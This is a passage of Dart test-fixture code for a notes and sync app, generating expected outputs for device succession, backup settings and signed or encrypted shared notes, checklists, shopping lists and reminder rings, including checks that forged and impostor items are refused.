    final ada = SigningKey.fromSeed(_seed);
    final device = deviceIdFromKey(ada.publicKey);
    final to = deviceIdFromKey(SigningKey.fromSeed(_joinerSeed).publicKey);
    final at = created.toIso8601String();
    final copy = ['copy', device, to, at, hash];
    final removed = ['removed', device, to, '2026-01-03T10:00:00.000Z'];
    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'created': at,
        'chunk': 1024,
        'contentKey': hex(contentKey),
        'innerLength': 2500,
        'hash': hash,
        'contacts': [
          for (final c in contacts) {'seed': hex(c.seed), 'legacyKey': hex(c.key), 'sheetCode': encodeRecoveryCode(c.key)},
        ],
        'notices': [
          for (final fields in [copy, removed]) {'fields': fields, 'bytes': utf8.decode(legacyNoticeBytes(fields)), 'sig': ada.sign(legacyNoticeBytes(fields))},
        ],
      })}\n',
    );
  } finally {
    work.deleteSync(recursive: true);
  }
}

/// A restored Device's statement that it succeeds the old one (obf-1169),
/// signed by the old Device of [_seed] for the new one of [_restoredSeed]
/// and a fixed certificate fingerprint, with its header; and the `local`
/// record of a folder Backup (locks, folders, paired Devices) a Device
/// with fixed settings writes as either app, and what each app takes of
/// a record holding things to pass over.
void _successorFixture(Directory root) {
  final out = Directory('${root.path}/successor')..createSync(recursive: true);
  final old = SigningKey.fromSeed(_seed);
  final next = SigningKey.fromSeed(_restoredSeed);
  final statement = SuccessorStatement.make(
    old,
    KeyRecord.make(next),
    'ab' * 32,
  );
  final store = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  );
  try {
    final settings = [
      ('appLock', 'true'),
      (
        'lockPin',
        r'pbkdf2-sha256$20000$00112233445566778899aabbccddeeff$'
            '${'0f' * 32}',
      ),
      ('lockBiometrics', 'false'),
      ('relockMinutes', '0'),
      ('lockedAreas', 'area:a,area:b'),
      ('lockedAreasFull', 'area:b'),
      ('folder', '/home/ada/sync'),
      ('backup:folder', '/home/ada/backups'),
      ('backup:weekly', 'off'),
      ('lan:port', '47110'),
      ('theme', 'dark'),
      ('folderRead:${'1' * 32}', '7'),
      ('tls:cert', 'AAAA'),
    ];
    for (final (key, value) in settings) {
      store.setLocalSetting(key, value);
    }
    store
      ..rememberDevice(
        PairedDevice(
          id: '2' * 32,
          name: 'Phone',
          fingerprint: 'cd' * 32,
          host: '192.168.1.20',
          port: 47111,
          lastSync: DateTime.utc(2026, 1, 5, 9),
        ),
      )
      ..rememberDevice(
        PairedDevice(
          id: '3' * 32,
          name: 'Ben',
          fingerprint: '',
          host: null,
          port: null,
          lastSync: DateTime.utc(2026, 1, 6, 9),
          shared: true,
        ),
      )
      ..setAutoSync('3' * 32, false)
      ..setHandAddress('2' * 32, '[FD00::1]:47112')
      ..noteHeldBy('2' * 32, {'2' * 32: 3});
    final crafted = {
      'app': 'phone',
      'settings': {
        'appLock': 'true',
        'lockPin': r'pbkdf2-sha256$0$aa$bb',
        'lockedAreas': 'area:a;drop',
        'relockMinutes': '07',
        'folder': 'content://tree/x',
        'backup:folder': 'line\nbreak',
        'lan:port': '65536',
        'paired:${'4' * 32}':
            '{"fingerprint":"","id":"${'4' * 32}","lastSync":"2026-01-05T09:00:00.000Z","name":"Tab"}',
        'paired:${'5' * 32}':
            '{"fingerprint":"","id":"${'6' * 32}","lastSync":"2026-01-05T09:00:00.000Z","name":"Posing"}',
        'paired:${'9' * 32}':
            '{"fingerprint":"","id":"${'9' * 32}","lastSync":"2026-01-05T09:00:00.000Z","name":"Far","port":70000}',
        'paired:${'7' * 32}':
            '{"fingerprint":"short","id":"${'7' * 32}","lastSync":"2026-01-05T09:00:00.000Z","name":"Bad"}',
        'autosync:${'4' * 32}': 'off',
        'autosync:${'8' * 32}': 'off',
        'address:${'4' * 32}': 'Tab.Local:80',
        'signseed': 'ff' * 32,
        'backup:key': 'AAAA',
        'tls:key': 'AAAA',
      },
    };
    List<List<String>> taken(Object? record, SettingsApp app) => [
      for (final (key, value) in takenLocal(record, app)) [key, value],
    ];
    final written = {
      for (final app in SettingsApp.values) app.name: localRecord(store, app),
    };
    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'oldSeed': hex(_seed),
        'newSeed': hex(_restoredSeed),
        'fingerprint': statement.fingerprint,
        'bytes': utf8.decode(successorBytes(old: statement.old, device: statement.device, publicKey: statement.key.publicKey, fingerprint: statement.fingerprint)),
        'statement': statement.toJson(),
        'header': statement.header,
        'settings': [
          for (final (key, value) in store.localSettingsWithPrefix(''))
            if (key != 'device' && key != 'signseed') [key, value],
        ],
        'written': written,
        'crafted': crafted,
        'taken': {
          for (final app in SettingsApp.values) app.name: {'written': taken(written[app.name], app), 'fromOther': taken(written[SettingsApp.values.firstWhere((a) => a != app).name], app), 'crafted': taken(crafted, app)},
        },
      })}\n',
    );
  } finally {
    store.close();
  }
}

/// Ada sends a Note with a Section, a Routine and a Reminder to Ben,
/// once signed only and once encrypted to his X25519 key, with counted
/// random bytes; Ben opens both and accepts. The send and the accept
/// are at a held clock with counted ids, so the desktop core writes the
/// same entries and files.
void _sentFixture(Directory root) {
  final out = Directory('${root.path}/sent')..createSync(recursive: true);
  final ada = _store();
  final ben = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ben');
  try {
    final note = Notes(ada).capture('Dentist on Friday, "Dr. Müller"');
    Notes(ada).amend(note.id, 'Bring the card\nand the form');
    Routines(ada).spawn(
      note.id,
      Schedule(start: Day(2026, 1, 9), times: [ClockTime(9, 30)]),
    );
    Routines(ada).spawn(
      note.id,
      Schedule(
        start: Day(2026, 1, 2),
        times: [ClockTime(8, 0), ClockTime(20, 0)],
        rule: Recurrence.parse('FREQ=WEEKLY;BYDAY=MO,TH'),
      ),
    );
    _write(File('${out.path}/sender.jsonl'), _log(ada));
    // Her Profile, as the app makes it at its first start, travels in
    // every file she sends (#51).
    ada.applyProfileDefaults(name: 'Ada');
    _write(
      File('${out.path}/settings.json'),
      '${_json.convert([
        for (final (key, value) in ada.localSettingsWithPrefix('profile')) [key, value],
      ])}\n',
    );
    final adaId = ada.ownProfile!.id;

    var ids = 0x300;
    Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
    _held = DateTime.utc(2026, 1, 3, 12);
    var mark = ada.currentSeq();
    final item = sentItemOf(ada, note.id);
    _writeAfter(ada, mark, File('${out.path}/sent.jsonl'));
    final signed = encodeSentItem(item, ada.signingKey);
    final box = ben.ownKeyRecord.boxKey!;
    final sealed = encodeSentItem(
      item,
      ada.signingKey,
      to: [box],
      random: _counted(4000),
    );
    File('${out.path}/signed.$sentItemExtension').writeAsBytesSync(signed);
    File('${out.path}/sealed.$sentItemExtension').writeAsBytesSync(sealed);

    final fromSigned = openSentItem(ben, signed);
    final fromSealed = openSentItem(ben, sealed);
    if (!fromSealed.encrypted ||
        fromSealed.item.encode() != fromSigned.item.encode()) {
      throw StateError('Ben did not read the same Sent Item twice');
    }
    // Ben does not know Ada yet: her item is held unseen until "Show"
    // (#91), once for both files, and accepted from there.
    ids = 0x3f0;
    _held = DateTime.utc(2026, 1, 4, 17);
    final held = receiveSentItem(ben, sealed);
    if (held is! HeldSentItem) throw StateError('Ben did not hold it');
    final again = receiveSentItem(ben, signed);
    if (again is! HeldSentItem || again.id != held.id) {
      throw StateError('Ben did not hold it once');
    }
    _write(File('${out.path}/held.json'), ben.pendingSet(held.id)!.encode());
    if (showHeldSentItem(ben, held.id)?.item.encode() !=
        fromSigned.item.encode()) {
      throw StateError('Ben does not see what is held');
    }
    ids = 0x400;
    _held = DateTime.utc(2026, 1, 4, 18);
    mark = ben.currentSeq();
    final accepted =
        acceptHeldSentItem(ben, held.id) ??
        (throw StateError('Ben did not accept it'));
    if (ben.pendingSets.isNotEmpty) {
      throw StateError('the held Sent Item outlived its Accept');
    }
    _writeAfter(ben, mark, File('${out.path}/accepted.jsonl'));
    final opened = fromSigned.item;
    final first = {
      'note': _note(Notes(ben).byId(accepted)!),
      'routines': [
        for (final r in Routines(
          ben,
        ).ofNote(accepted)..sort((a, b) => a.id.compareTo(b.id)))
          _routine(r),
      ],
    };
    final acceptedAgain = openSentItem(ben, signed);
    final keptFirst = _personSettings(ben);
    final authorFirst = ben.authorOf(accepted)?.id;

    // Ben makes it his own: his text, an Amend, an Area, an Importance,
    // a Done mark and a Reminder of his.
    ids = 0x500;
    _held = DateTime.utc(2026, 1, 5, 9);
    mark = ben.currentSeq();
    Notes(ben).edit(accepted, 'Dentist on Friday (Dr. Müller)');
    Notes(ben).amend(accepted, 'Ask about the bill');
    final health = Places(ben).addArea('Health');
    Notes(ben).file(accepted, health.id);
    Notes(ben).setImportance(accepted, Importance.important);
    final weekly = Routines(ben)
        .ofNote(accepted)
        .firstWhere((r) => !r.isReminder);
    Routines(ben)
        .markDone(weekly.id, Occurrence(Day(2026, 1, 5), ClockTime(8, 0)));
    Routines(ben).spawn(
      accepted,
      Schedule(start: Day(2026, 1, 7), times: [ClockTime(18, 0)]),
    );
    _writeAfter(ben, mark, File('${out.path}/receiver.jsonl'));

    // Ada changes the text, amends, moves the Reminder from Friday 09:30
    // to Thursday 14:00, takes the weekly Routine away and adds a daily
    // one, then sends the update, signed only.
    ids = 0x600;
    _held = DateTime.utc(2026, 1, 6, 10);
    mark = ada.currentSeq();
    Notes(ada).edit(note.id, 'Dentist on Thursday, "Dr. Müller"');
    Notes(ada).amend(note.id, 'Room 3 now');
    final adaRoutines = Routines(ada).ofNote(note.id);
    Routines(ada).reschedule(
      adaRoutines.firstWhere((r) => r.isReminder).id,
      Schedule(start: Day(2026, 1, 8), times: [ClockTime(14, 0)]),
    );
    Routines(ada).trash(adaRoutines.firstWhere((r) => !r.isReminder).id);
    Routines(ada).spawn(
      note.id,
      Schedule(
        start: Day(2026, 1, 6),
        times: [ClockTime(7, 30)],
        rule: Recurrence.parse('FREQ=DAILY'),
      ),
    );
    _writeAfter(ada, mark, File('${out.path}/changed.jsonl'));
    // She renames herself: the update brings her newer Profile.
    ada.renameOwnProfile('Ada Lovelace');
    _held = DateTime.utc(2026, 1, 6, 11);
    mark = ada.currentSeq();
    final update = encodeSentItem(sentItemOf(ada, note.id), ada.signingKey);
    _writeAfter(ada, mark, File('${out.path}/update.jsonl'));
    File('${out.path}/update.$sentItemExtension').writeAsBytesSync(update);

    // Ben applies it.
    ids = 0x700;
    _held = DateTime.utc(2026, 1, 7, 8);
    final toUpdate = openSentItem(ben, update);
    final changes =
        toUpdate.changes ?? (throw StateError('Ben sees no update'));
    mark = ben.currentSeq();
    // He compared her short code in person before applying it.
    acceptSentItem(ben, toUpdate.item, verified: true);
    final keptUpdated = _personSettings(ben);
    _writeAfter(ben, mark, File('${out.path}/updated.jsonl'));
    final updated = _received(ben, accepted);
    final stale = openSentItem(ben, signed).state.name;

    // Ada cancels it; Ben accepts the cancellation.
    _held = DateTime.utc(2026, 1, 8, 7);
    mark = ada.currentSeq();
    final cancel = encodeSentItem(
      sentItemOf(ada, note.id, cancel: true),
      ada.signingKey,
    );
    _writeAfter(ada, mark, File('${out.path}/cancel.jsonl'));
    File('${out.path}/cancel.$sentItemExtension').writeAsBytesSync(cancel);
    ids = 0x800;
    _held = DateTime.utc(2026, 1, 8, 12);
    final toCancel = openSentItem(ben, cancel);
    if (ben.authorOf(accepted)?.name != 'Ada Lovelace') {
      throw StateError('Ben does not see her newer Profile');
    }
    mark = ben.currentSeq();
    acceptSentItem(ben, toCancel.item);
    _writeAfter(ben, mark, File('${out.path}/cancelled.jsonl'));

    // Eve signs a cancellation of Ada's id with her own key.
    final eve = Store.inMemory(
      clock: _clock,
      newKey: () => SigningKey.fromSeed(Uint8List(32)..fillRange(0, 32, 9)),
    )..applyProfileDefaults(name: 'Eve');
    final forged = encodeSentItem(
      SentItem(
        id: opened.id,
        version: 9,
        cancel: true,
        from: eve.ownKeyRecord,
        profile: SignedProfile.fromJson(eve.ownProfileForOthers)!,
        text: 'Cancelled',
      ),
      eve.signingKey,
    );
    File('${out.path}/forged.$sentItemExtension').writeAsBytesSync(forged);
    var refused = false;
    try {
      openSentItem(ben, forged);
    } on SentItemNotFromSender {
      refused = true;
    }
    // Eve signs a Note of her own with Ada's Profile in it.
    final impostor = encodeSentItem(
      SentItem(
        id: 'f' * 32,
        version: 1,
        from: eve.ownKeyRecord,
        profile: SignedProfile.fromJson(ada.ownProfileForOthers)!,
        text: 'Hello, it is Ada',
      ),
      eve.signingKey,
    );
    File('${out.path}/impostor.$sentItemExtension').writeAsBytesSync(impostor);
    try {
      openSentItem(ben, impostor);
      refused = false;
    } on NotASentItem {
      // As it must be.
    }
    final elsewhere = openSentItem(eve, cancel).state.name;
    eve.close();
    if (!refused) throw StateError('Ben took a forged file');

    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'box': base64.encode(box),
        'item': {
          'id': opened.id,
          'version': opened.version,
          'device': opened.from.device,
          'text': opened.text,
          'sections': [
            for (final s in opened.sections) {'text': s.text, 'captured': s.captured.toIso8601String()},
          ],
          'routines': [
            for (final r in opened.routines) {
                'id': r.id,
                'start': '${r.schedule.start}',
                'times': [for (final t in r.schedule.times) '$t'],
                'rule': r.schedule.rule?.format(),
              },
          ],
        },
        'sender': {'id': adaId, 'name': fromSigned.sender.name, 'code': fromSigned.code},
        'trust': fromSigned.trust.name,
        'people': keptFirst,
        'author': authorFirst,
        'state': fromSigned.state.name,
        'accepted': accepted,
        ...first,
        'acceptedAgain': acceptedAgain.accepted,
        'stateAgain': acceptedAgain.state.name,
        'held': {'id': held.id, 'sender': held.sender.name, 'at': held.held.toIso8601String()},
        'update': {
          'version': toUpdate.item.version,
          'state': toUpdate.state.name,
          'changes': {
            'textBefore': changes.textBefore,
            'textEdited': changes.textEdited,
            'sectionsAdded': [for (final s in changes.sectionsAdded) s.text],
            'rescheduled': [
              for (final r in changes.rescheduled) {'routine': r.routine, 'before': _schedule(r.before), 'after': _schedule(r.after)},
            ],
            'routinesAdded': [for (final r in changes.routinesAdded) r.id],
            'routinesRemoved': [for (final r in changes.routinesRemoved) r.id],
            'restores': changes.restores,
          },
          ...updated,
          'sender': toUpdate.sender.name,
          'trust': toUpdate.trust.name,
          'people': keptUpdated,
          'stale': stale,
        },
        'cancel': {'version': toCancel.item.version, 'state': toCancel.state.name, 'trust': toCancel.trust.name, ..._received(ben, accepted), 'elsewhere': elsewhere, 'forged': 'notFromSender', 'impostor': 'notASentItem'},
      })}\n',
    );
  } finally {
    ada.close();
    ben.close();
  }
}

/// Ada sends a Checklist to Ben, who accepts it and makes it his own;
/// she changes it, then turns it back into a plain Note, and he applies
/// both updates (ADR 0030). Everything after her log is at held clocks.
void _sentChecklistFixture(Directory root) {
  final out = Directory('${root.path}/sent-checklist')
    ..createSync(recursive: true);
  final ada = _store();
  final ben = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ben');
  try {
    final note = Notes(ada).capture('Packing\nSocks\n  Blue\n✓ Tent\nMap').id;
    Checklists(ada).make(note);
    _write(File('${out.path}/sender.jsonl'), _log(ada));
    ada.applyProfileDefaults(name: 'Ada');
    _write(
      File('${out.path}/settings.json'),
      '${_json.convert([
        for (final (key, value) in ada.localSettingsWithPrefix('profile')) [key, value],
      ])}\n',
    );
    String line(Store store, String note, String text) =>
        Checklists(store)
            .byNote(note)!
            .lines
            .firstWhere((l) => l.text == text)
            .id;
    Map<String, Object?> changesOf(SentItemChanges c) => {
      'makesChecklist': c.makesChecklist,
      'makesPlain': c.makesPlain,
      'linesAdded': [
        for (final l in c.linesAdded)
          {
            'id': l.id,
            'text': l.text,
            'indent': l.indent,
            'checked': l.checked,
          },
      ],
      'linesRenamed': [
        for (final r in c.linesRenamed) [r.line, r.before, r.after],
      ],
      'linesRemoved': [for (final l in c.linesRemoved) l.id],
      'textBefore': c.textBefore,
    };
    Map<String, Object?> readOf(Store store, String id) => {
      'text': Notes(store).byId(id)!.text,
      'unsorted': Notes(store).byId(id)!.isUnsorted,
      'list': switch (Checklists(store).byNote(id)) {
        final list? => _checklist(list),
        null => null,
      },
    };

    var ids = 0xa00;
    Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
    _held = DateTime.utc(2026, 1, 3, 12);
    var mark = ada.currentSeq();
    final item = sentItemOf(ada, note);
    _writeAfter(ada, mark, File('${out.path}/sent.jsonl'));
    final file = encodeSentItem(item, ada.signingKey);
    File('${out.path}/checklist.$sentItemExtension').writeAsBytesSync(file);

    ids = 0xb00;
    _held = DateTime.utc(2026, 1, 4, 18);
    mark = ben.currentSeq();
    final opened = openSentItem(ben, file);
    final got =
        acceptSentItem(ben, opened.item) ??
        (throw StateError('Ben did not accept it'));
    _writeAfter(ben, mark, File('${out.path}/accepted.jsonl'));
    final first = readOf(ben, got);

    ids = 0xc00;
    _held = DateTime.utc(2026, 1, 5, 9);
    mark = ben.currentSeq();
    Checklists(ben).check(line(ben, got, 'Socks'));
    Checklists(ben).add(got, 'Torch');
    _writeAfter(ben, mark, File('${out.path}/receiver.jsonl'));

    ids = 0xd00;
    _held = DateTime.utc(2026, 1, 6, 10);
    mark = ada.currentSeq();
    Checklists(ada).rename(line(ada, note, 'Blue'), 'Blue socks');
    Checklists(ada).delete(line(ada, note, 'Tent'));
    Checklists(ada).add(note, 'Pegs', indent: true);
    _writeAfter(ada, mark, File('${out.path}/changed.jsonl'));
    _held = DateTime.utc(2026, 1, 6, 11);
    mark = ada.currentSeq();
    final update = encodeSentItem(sentItemOf(ada, note), ada.signingKey);
    _writeAfter(ada, mark, File('${out.path}/update.jsonl'));
    File('${out.path}/update.$sentItemExtension').writeAsBytesSync(update);

    ids = 0xe00;
    _held = DateTime.utc(2026, 1, 7, 8);
    final toUpdate = openSentItem(ben, update);
    final changes = toUpdate.changes ?? (throw StateError('no update'));
    mark = ben.currentSeq();
    acceptSentItem(ben, toUpdate.item);
    _writeAfter(ben, mark, File('${out.path}/updated.jsonl'));
    final second = readOf(ben, got);

    ids = 0xf00;
    _held = DateTime.utc(2026, 1, 8, 7);
    mark = ada.currentSeq();
    Checklists(ada).toPlain(note);
    final plain = encodeSentItem(sentItemOf(ada, note), ada.signingKey);
    _writeAfter(ada, mark, File('${out.path}/plain.jsonl'));
    File('${out.path}/plain.$sentItemExtension').writeAsBytesSync(plain);

    ids = 0x1000;
    _held = DateTime.utc(2026, 1, 8, 12);
    final toPlain = openSentItem(ben, plain);
    final plainChanges = toPlain.changes ?? (throw StateError('no update'));
    mark = ben.currentSeq();
    acceptSentItem(ben, toPlain.item);
    _writeAfter(ben, mark, File('${out.path}/plained.jsonl'));
    final third = readOf(ben, got);

    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'lines': [
          for (final l in opened.item.lines ?? const <SentLine>[]) {'id': l.id, 'text': l.text, 'indent': l.indent, 'checked': l.checked},
        ],
        'accepted': got,
        'first': first,
        'update': changesOf(changes),
        'second': second,
        'plain': changesOf(plainChanges),
        'third': third,
      })}\n',
    );
  } finally {
    ada.close();
    ben.close();
  }
}

/// Ada sends a Shopping List to Ben, its Lines with their reappear
/// times and all open on arrival; he accepts it and makes it his own; she
/// changes it, then turns it back into a plain Note, and he applies both
/// updates (ADR 0030). Everything after her log is at held clocks.
void _sentShoppingFixture(Directory root) {
  final out = Directory('${root.path}/sent-shopping')
    ..createSync(recursive: true);
  final ada = _store();
  final ben = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ben');
  DateTime utc(DateTime at) => at;
  String line(Store store, String note, String text) =>
      ShoppingLists(store)
          .byNote(note, utc)!
          .lines
          .firstWhere((l) => l.text == text)
          .id;
  try {
    final note = Notes(ada).capture('Groceries\nMilk\nBread\nEggs').id;
    final lists = ShoppingLists(ada);
    lists.make(note);
    lists.setReappear(
      line(ada, note, 'Eggs'),
      Reappear.after(2, ReappearUnit.week),
    );
    // Bread is Once as a new Line is (obf-1356); Milk set to none.
    lists.setReappear(line(ada, note, 'Milk'), Reappear.unset);
    lists.check(line(ada, note, 'Bread'), utc);
    lists.check(line(ada, note, 'Milk'), utc);
    _write(File('${out.path}/sender.jsonl'), _log(ada));
    ada.applyProfileDefaults(name: 'Ada');
    _write(
      File('${out.path}/settings.json'),
      '${_json.convert([
        for (final (key, value) in ada.localSettingsWithPrefix('profile')) [key, value],
      ])}\n',
    );
    Map<String, Object?> changesOf(SentItemChanges c) => {
      'makesShoppingList': c.makesShoppingList,
      'makesChecklist': c.makesChecklist,
      'makesPlain': c.makesPlain,
      'linesAdded': [
        for (final l in c.linesAdded)
          {'id': l.id, 'text': l.text, 'reappear': l.reappear?.code},
      ],
      'linesRenamed': [
        for (final r in c.linesRenamed) [r.line, r.before, r.after],
      ],
      'linesRemoved': [for (final l in c.linesRemoved) l.id],
    };
    Map<String, Object?> readOf(Store store, String id) => {
      'text': Notes(store).byId(id)!.text,
      'unsorted': Notes(store).byId(id)!.isUnsorted,
      'list': switch (ShoppingLists(store).byNote(id, utc)) {
        final list? => _shoppingList(list),
        null => null,
      },
    };

    var ids = 0xa00;
    Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
    _held = DateTime.utc(2026, 1, 3, 12);
    var mark = ada.currentSeq();
    final item = sentItemOf(ada, note);
    _writeAfter(ada, mark, File('${out.path}/sent.jsonl'));
    final file = encodeSentItem(item, ada.signingKey);
    File('${out.path}/shopping.$sentItemExtension').writeAsBytesSync(file);

    ids = 0xb00;
    _held = DateTime.utc(2026, 1, 4, 18);
    mark = ben.currentSeq();
    final opened = openSentItem(ben, file);
    final got =
        acceptSentItem(ben, opened.item) ??
        (throw StateError('Ben did not accept it'));
    _writeAfter(ben, mark, File('${out.path}/accepted.jsonl'));
    final first = readOf(ben, got);

    ids = 0xc00;
    _held = DateTime.utc(2026, 1, 5, 9);
    mark = ben.currentSeq();
    ShoppingLists(ben).check(line(ben, got, 'Eggs'), utc);
    ShoppingLists(ben).add(got, 'Coffee', utc);
    _writeAfter(ben, mark, File('${out.path}/receiver.jsonl'));

    ids = 0xd00;
    _held = DateTime.utc(2026, 1, 6, 10);
    mark = ada.currentSeq();
    lists.rename(line(ada, note, 'Eggs'), 'Free-range eggs');
    lists.delete(line(ada, note, 'Milk'));
    lists.add(note, 'Tea', utc);
    _writeAfter(ada, mark, File('${out.path}/changed.jsonl'));
    _held = DateTime.utc(2026, 1, 6, 11);
    mark = ada.currentSeq();
    final update = encodeSentItem(sentItemOf(ada, note), ada.signingKey);
    _writeAfter(ada, mark, File('${out.path}/update.jsonl'));
    File('${out.path}/update.$sentItemExtension').writeAsBytesSync(update);

    ids = 0xe00;
    _held = DateTime.utc(2026, 1, 7, 8);
    final toUpdate = openSentItem(ben, update);
    final changes = toUpdate.changes ?? (throw StateError('no update'));
    mark = ben.currentSeq();
    acceptSentItem(ben, toUpdate.item);
    _writeAfter(ben, mark, File('${out.path}/updated.jsonl'));
    final second = readOf(ben, got);

    ids = 0xf00;
    _held = DateTime.utc(2026, 1, 8, 7);
    mark = ada.currentSeq();
    lists.toPlain(note, utc);
    final plain = encodeSentItem(sentItemOf(ada, note), ada.signingKey);
    _writeAfter(ada, mark, File('${out.path}/plain.jsonl'));
    File('${out.path}/plain.$sentItemExtension').writeAsBytesSync(plain);

    ids = 0x1000;
    _held = DateTime.utc(2026, 1, 8, 12);
    final toPlain = openSentItem(ben, plain);
    final plainChanges = toPlain.changes ?? (throw StateError('no update'));
    mark = ben.currentSeq();
    acceptSentItem(ben, toPlain.item);
    _writeAfter(ben, mark, File('${out.path}/plained.jsonl'));
    final third = readOf(ben, got);

    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'shopping': opened.item.shopping,
        'lines': [
          for (final l in opened.item.lines ?? const <SentLine>[]) {'id': l.id, 'text': l.text, 'indent': l.indent, 'checked': l.checked, 'reappear': l.reappear?.code},
        ],
        'accepted': got,
        'first': first,
        'update': changesOf(changes),
        'second': second,
        'plain': changesOf(plainChanges),
        'third': third,
      })}\n',
    );
  } finally {
    ada.close();
    ben.close();
  }
}

/// What a Routine's Ring reads as in the `sent-ring` and `pack-ring`
/// fixtures (obf-1259): its parts, whether it is of a later version, its
/// sound of one's own and whether its bytes are here.
Map<String, Object?> _ringRead(Store store, Routine r) => {
  'id': r.id,
  'start': '${r.schedule.start}',
  'sound': r.sound,
  'renag': r.renag?.inMinutes,
  'escalation': r.escalation,
  'ringNewer': r.ringNewer,
  'own': switch (r.ownSound) {
    final own? => {
      'hash': own.hash,
      'name': own.name,
      'ms': own.ms,
      'here': store.sound(own.hash) != null,
    },
    null => null,
  },
};

/// The Rings of the Routines of the Note [note] on [store], by id.
List<Object?> _ringsOf(Store store, String note) => [
  for (final r in Routines(
    store,
  ).ofNote(note)..sort((a, b) => a.id.compareTo(b.id)))
    _ringRead(store, r),
];

/// [payload] signed by [key] as a Sent Item, signed only: as
/// [encodeSentItem] writes it, for a payload changed by hand.
Uint8List _signedSentItem(String payload, SigningKey key) => utf8.encode(
  jsonEncode({
    'item': payload,
    'sig': key.sign(utf8.encode('${SentAs.signed}$payload')),
  }),
);

/// Ada sends a Note whose Routines and Reminder carry Rings to Ben, a
/// sound of one's own among them (obf-1259, ADR 0015); he accepts it and
/// changes a sound and a Re-nag; she changes hers and sends the update,
/// which changes only the parts he left as she sent them. A Ring of a
/// later version is not taken, and three damaged Rings make no Sent Item.
/// Everything after her log is at held clocks.
void _sentRingFixture(Directory root) {
  final out = Directory('${root.path}/sent-ring')..createSync(recursive: true);
  final ada = _store();
  final ben = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ben');
  try {
    final routines = Routines(ada);
    final note = Notes(ada).capture('Pills').id;
    final daily = Recurrence.parse('FREQ=DAILY');
    final morning = routines
        .spawn(
          note,
          Schedule(
            start: Day(2026, 1, 1),
            times: [ClockTime(8, 0)],
            rule: daily,
          ),
        )
        .id;
    routines
      ..setSound(morning, 'bell')
      ..setRenag(morning, const Duration(minutes: 10))
      ..setEscalation(morning, 3);
    final evening = routines
        .spawn(
          note,
          Schedule(
            start: Day(2026, 1, 1),
            times: [ClockTime(20, 0)],
            rule: daily,
          ),
        )
        .id;
    routines
      ..setOwnSound(evening, _ownSound('pills'), name: 'Pills.m4a', ms: 2500)
      ..setEscalation(evening, 2);
    final refill = routines
        .spawn(
          note,
          Schedule(start: Day(2026, 1, 20), times: [ClockTime(9, 0)]),
        )
        .id;
    _write(File('${out.path}/sender.jsonl'), _log(ada));
    ada.applyProfileDefaults(name: 'Ada');
    _write(
      File('${out.path}/settings.json'),
      '${_json.convert([
        for (final (key, value) in ada.localSettingsWithPrefix('profile')) [key, value],
      ])}\n',
    );

    var ids = 0xa00;
    Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
    _held = DateTime.utc(2026, 1, 3, 12);
    var mark = ada.currentSeq();
    final item = sentItemOf(ada, note);
    _writeAfter(ada, mark, File('${out.path}/sent.jsonl'));
    final file = encodeSentItem(item, ada.signingKey);
    File('${out.path}/ring.$sentItemExtension').writeAsBytesSync(file);

    ids = 0xb00;
    _held = DateTime.utc(2026, 1, 4, 18);
    mark = ben.currentSeq();
    final opened = openSentItem(ben, file);
    final got =
        acceptSentItem(ben, opened.item) ??
        (throw StateError('Ben did not accept it'));
    _writeAfter(ben, mark, File('${out.path}/accepted.jsonl'));
    final first = _ringsOf(ben, got);

    // Ben makes the morning ring with the marimba and the evening re-nag
    // every 5 minutes.
    String his(Day start, int hour) => Routines(ben)
        .ofNote(got)
        .firstWhere(
          (r) =>
              r.schedule.start == start && r.schedule.times.first.hour == hour,
        )
        .id;
    ids = 0xc00;
    _held = DateTime.utc(2026, 1, 5, 9);
    mark = ben.currentSeq();
    Routines(ben)
      ..setSound(his(Day(2026, 1, 1), 8), 'marimba')
      ..setRenag(his(Day(2026, 1, 1), 20), const Duration(minutes: 5));
    _writeAfter(ben, mark, File('${out.path}/receiver.jsonl'));

    // Ada: the morning urgent every 15 minutes, the evening a recording
    // and no Escalation, the Reminder the chime.
    ids = 0xd00;
    _held = DateTime.utc(2026, 1, 6, 10);
    mark = ada.currentSeq();
    routines
      ..setSound(morning, 'urgent')
      ..setRenag(morning, const Duration(minutes: 15))
      ..setOwnSound(evening, _ownSound('pills, louder'), ms: 3000)
      ..setEscalation(evening, null)
      ..setSound(refill, 'chime');
    _writeAfter(ada, mark, File('${out.path}/changed.jsonl'));
    _held = DateTime.utc(2026, 1, 6, 11);
    mark = ada.currentSeq();
    final update = encodeSentItem(sentItemOf(ada, note), ada.signingKey);
    _writeAfter(ada, mark, File('${out.path}/update.jsonl'));
    File('${out.path}/update.$sentItemExtension').writeAsBytesSync(update);

    ids = 0xe00;
    _held = DateTime.utc(2026, 1, 7, 8);
    final toUpdate = openSentItem(ben, update);
    final changes = toUpdate.changes ?? (throw StateError('no update'));
    mark = ben.currentSeq();
    acceptSentItem(ben, toUpdate.item);
    _writeAfter(ben, mark, File('${out.path}/updated.jsonl'));
    final second = _ringsOf(ben, got);
    final pillsHash = _ringRead(ada, Routines(ada).byId(evening)!)['own'];

    // Changed by hand and signed again: a Ring of a later version, and a
    // sound none of the shipped, are not taken; a sound of one's own of
    // 30 seconds, a Re-nag of 0 and bytes not of the hash named make no
    // Sent Item.
    final payload =
        (jsonDecode(utf8.decode(update)) as Map<String, Object?>)['item']!
            as String;
    String changedOnce(String from, String to) {
      if (!payload.contains(from)) throw StateError('no $from to change');
      return payload.replaceFirst(from, to);
    }

    const ring = '"ring":{"escalation":3,"renag":15,"sound":"urgent"}';
    final ownHash = ownSoundOf(Routines(ada).byId(evening)!.sound)!;
    final variants = {
